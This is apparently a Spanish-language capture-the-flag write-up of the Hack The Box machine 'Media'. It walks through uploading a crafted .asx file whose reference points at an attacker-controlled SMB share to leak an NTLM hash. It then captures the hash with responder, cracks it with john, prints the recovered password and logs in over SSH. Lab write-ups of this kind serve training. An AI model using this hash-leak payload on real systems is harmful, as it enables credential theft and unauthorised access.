---
hidden: true
icon: microsoft
---

# Media

{% embed url="https://app.hackthebox.com/machines/media" %}

{% hint style="warning" %}
**Skills:**

*
{% endhint %}

subimos el fichero&#x20;

Upload a brief introduction video (compatible with Windows Media Player):

<figure><img src="../../.gitbook/assets/image (3401).png" alt=""><figcaption></figcaption></figure>

{% embed url="https://github.com/transilienceai/communitytools/blob/main/skills/server-side/reference/scenarios/file-upload/ntlm-hash-leak-via-media-upload.md" %}

subimos un arcghivo con este contenido video.asx

```bash
<asx version="3.0">
  <title>Leak</title>
  <entry>
    <title></title>
    <ref href="file://10.10.14.40\\share\\track.mp3" />
  </entry>
</asx>
```

y nos ponemos en escucha con responder&#x20;

```bash
responder -I tun0
```

y capturamos el hash

<figure><img src="../../.gitbook/assets/image (3377).png" alt=""><figcaption></figcaption></figure>



crackeamos el hash&#x20;

```bash
john --wordlist=`fzf-wordlists` hash
```

<figure><img src="../../.gitbook/assets/image (3399).png" alt=""><figcaption></figcaption></figure>

media\enox

* 1234virus@

nos conectamos&#x20;

```bash
ssh enox@10.129.234.67
```

<figure><img src="../../.gitbook/assets/image (3400).png" alt=""><figcaption></figcaption></figure>

